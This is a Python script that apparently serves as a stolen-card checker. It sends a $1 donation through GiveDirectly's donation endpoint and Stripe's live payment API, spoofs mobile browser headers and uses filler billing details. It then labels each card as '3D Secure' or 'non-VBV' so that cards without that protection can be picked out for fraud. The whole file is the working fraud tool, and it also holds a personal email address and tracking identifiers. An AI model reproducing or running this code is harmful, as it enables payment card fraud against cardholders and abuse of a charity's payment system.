import requests

import sys

if len(sys.argv) != 5:
    print("❌ Usage: python script.py <card> <mm> <yy> <cvv>")
    sys.exit(1)

cc, mm, yy, cvv = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]

headers = {
    'authority': 'donate.givedirectly.org',
    'accept': '*/*',
    'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
    'content-type': 'application/json',
    'origin': 'https://donate.givedirectly.org',
    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
}

json_data = {
    'cents': 100,
    'frequency': 'once',
    'campaignName': 'Pending vote - Large Lump Sum',
    'subscribeToEmailList': True,
    'emailAddress': 'antifiednull945@gmail.com',
    'firstName': 'AntifiedNull',
    'lastName': 'Prateek',
    'googleAnalyticsId': '180179410.1751039181',
    'postHogId': '0197b211-7444-7352-a704-efefd90a05b5',
}

response = requests.post('https://donate.givedirectly.org/payment-intent', headers=headers, json=json_data)

zz = response.json()
client = zz["clientSecret"]
intent = zz["paymentIntent"]

# SECOND REQUEST

url = f'https://api.stripe.com/v1/payment_intents/{intent}/confirm'

headers = {
    'authority': 'api.stripe.com',
    'accept': 'application/json',
    'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://js.stripe.com',
    'referer': 'https://js.stripe.com/',
    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
}


data = f"""\
return_url=https%3A%2F%2Fdonate.givedirectly.org%2Fthank-you%3Fr.fullName%3DAntifiedNull%2BPrateek%26r.firstName%3DAntifiedNull%26r.lastName%3DPrateek%26r.emailAddress%3Dantifiednull945%2540gmail.com%26r.donationId%3D21f773714fbe7cfa%26r.amount%3D1%26r.frequency%3Donce%26r.campaignName%3DPending%2Bvote%2B-%2BLarge%2BLump%2BSum%26r.postHogId%3D0197b211-7444-7352-a704-efefd90a05b5%26r.timestamp%3D1751039459907&\
payment_method_data[billing_details][name]=AntifiedNull+Prateek&\
payment_method_data[billing_details][email]=antifiednull945%40gmail.com&\
payment_method_data[billing_details][address][country]=YE&\
payment_method_data[type]=card&\
payment_method_data[card][number]={cc}&\
payment_method_data[card][cvc]={cvv}&\
payment_method_data[card][exp_year]={yy}&\
payment_method_data[card][exp_month]={mm}&\
payment_method_data[allow_redisplay]=unspecified&\
payment_method_data[payment_user_agent]=stripe.js%2F357b70da1d%3B+stripe-js-v3%2F357b70da1d%3B+payment-element%3B+deferred-intent%3B+autopm&\
payment_method_data[referrer]=https%3A%2F%2Fdonate.givedirectly.org&\
payment_method_data[time_on_page]=40768&\
payment_method_data[client_attribution_metadata][client_session_id]=7807e725-2dc8-486e-b771-86e00602cfa4&\
payment_method_data[client_attribution_metadata][merchant_integration_source]=elements&\
payment_method_data[client_attribution_metadata][merchant_integration_subtype]=payment-element&\
payment_method_data[client_attribution_metadata][merchant_integration_version]=2021&\
payment_method_data[client_attribution_metadata][payment_intent_creation_flow]=deferred&\
payment_method_data[client_attribution_metadata][payment_method_selection_flow]=automatic&\
payment_method_data[guid]=53265c9b-cd82-4ccc-90bb-d24aae8f68e19192ae&\
payment_method_data[muid]=4880fb07-fda7-41ee-bc24-8eb2f06b44fbeefb1c&\
payment_method_data[sid]=72b39493-b70e-445d-a9f4-a2b78ed8f6daafc683&\
expected_payment_method_type=card&\
client_context[currency]=usd&\
client_context[mode]=payment&\
client_context[setup_future_usage]=off_session&\
use_stripe_sdk=true&\
key=pk_live_B3imPhpDAew8RzuhaKclN4Kd&\
client_secret={client}
""".replace('\n', '')


response = requests.post(url=url, headers=headers,data=data)

result = response.json()

# Check if 3D Secure is required
if result.get("status") == "requires_action":
    next_action = result.get("next_action", {})
    if next_action.get("type") == "use_stripe_sdk":
        sdk_info = next_action.get("use_stripe_sdk", {})
        if sdk_info.get("type") == "stripe_3ds2_fingerprint":
            print("VBV BIN 🥺")
else:
    print("NON - VBV BIN 🔥")
    